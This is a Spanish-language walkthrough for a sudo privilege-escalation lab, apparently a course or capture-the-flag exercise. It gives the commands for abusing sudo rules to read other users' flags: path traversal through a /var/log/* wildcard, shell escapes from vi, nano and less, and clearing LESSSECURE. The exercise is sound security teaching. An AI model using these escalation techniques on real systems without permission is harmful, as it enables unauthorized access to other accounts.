# B1 - Sudo

En GitHub, cada bloque tiene un botón de copiar arriba a la derecha.
En la terminal de Kali pegá con **Ctrl+Shift+V** y apretá Enter.

> Todo esto necesita la VM levantada (`10.168.192.7`). Asumo que estás en `~/Descargas` en
> Kali (ahí tenés las claves). No hay nada precalculable offline.

---

## 1. Sudo 101

📍 **Kali, en `~/Descargas`**

```bash
ssh -p 2262 -i alice_ecdsa alice@10.168.192.7
```

📍 **Ya conectado como `alice@VM`**:

```bash
sudo -l
# User alice may run: (bob) NOSETENV: NOPASSWD: /home/bob/reveal_bob_flag
sudo -u bob /home/bob/reveal_bob_flag
```

---

## 2. Meow

📍 **Kali, en `~/Descargas`**

```bash
chmod 0600 charlie_ecdsa
ssh -p 2262 -i charlie_ecdsa charlie@10.168.192.7
```

📍 **Ya conectado como `charlie@VM`**:

```bash
sudo -l
# (darleen) NOSETENV: NOPASSWD: /bin/cat /home/darleen/darleen_flag  (y otros: ls, stat, sha1sum, /var/log/*)
sudo -u darleen /bin/cat /home/darleen/darleen_flag
```

---

## 3. Path Traversal

📍 **Seguís como `charlie@VM`** (misma sesión del punto 2). Con permiso para `cat /var/log/*`, usar `..` para salir del directorio:

```bash
sudo -u darleen /bin/cat /var/log/../../home/darleen/Downloads/darleen_flag2
```

---

## 4. Shell Escape

📍 **Kali, en `~/Descargas`**

```bash
chmod 0600 finn_ecdsa
ssh -p 2262 -i finn_ecdsa finn@10.168.192.7
```

📍 **Ya conectado como `finn@VM`**:

```bash
sudo -l
# (gaia) NOSETENV: NOPASSWD: /usr/bin/less|vi|nano /home/gaia/hacker_manifest
```

Con `vi` (seguís como `finn@VM`):
```bash
sudo -u gaia /usr/bin/vi /home/gaia/hacker_manifest
```
Presionar `Esc` y escribir `:!sh`, después (ahora estás en una shell como `gaia`, dentro de la misma sesión):
```bash
cd /home/gaia
chmod 0600 gaia_flag
cat gaia_flag
```

Con `nano`: Ctrl+R, Ctrl+X para ejecutar comandos. Con `less`: `!` para ejecutar comandos.

---

## 5. Env

📍 **Kali, en `~/Descargas`**

```bash
chmod 0600 mallory_ecdsa
ssh -p 2262 -i mallory_ecdsa mallory@10.168.192.7
```

📍 **Ya conectado como `mallory@VM`**:

```bash
sudo -u eve env
# LESSSECURE=1

LESSSECURE= sudo -u eve env
# ahora aparece LESSSECURE= (vacío)

LESSSECURE= sudo -u eve less /home/eve/fun
# dentro de less: :e /home/eve/eve_flag
```
